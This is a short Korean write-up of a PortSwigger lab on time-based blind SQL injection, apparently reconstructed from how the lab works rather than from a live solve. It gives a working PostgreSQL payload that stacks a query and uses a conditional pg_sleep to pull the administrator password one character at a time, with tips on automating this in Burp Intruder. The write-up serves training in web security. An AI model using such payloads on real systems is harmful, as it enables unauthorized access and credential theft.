# Blind SQLi: 시간 지연으로 정보 추출

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

시간 지연을 조건과 결합해 administrator 비밀번호를 한 글자씩 알아낸다.

## 풀이

조건이 참일 때만 sleep하도록 `CASE WHEN` 을 쓴다(PostgreSQL).

```
xyz'%3BSELECT CASE WHEN (username='administrator' AND SUBSTRING(password,1,1)='a')
    THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

10초 지연이 발생하면 그 글자가 맞다. 위치를 늘려 가며 반복한다.

## 포인트

- `%3B` 는 `;` 의 URL 인코딩. 문장을 분리해 새 SELECT를 실행한다.
- Intruder로 위치·문자를 돌리되, 응답 시간(Columns에 Response received 추가)으로 참을 판별한다.
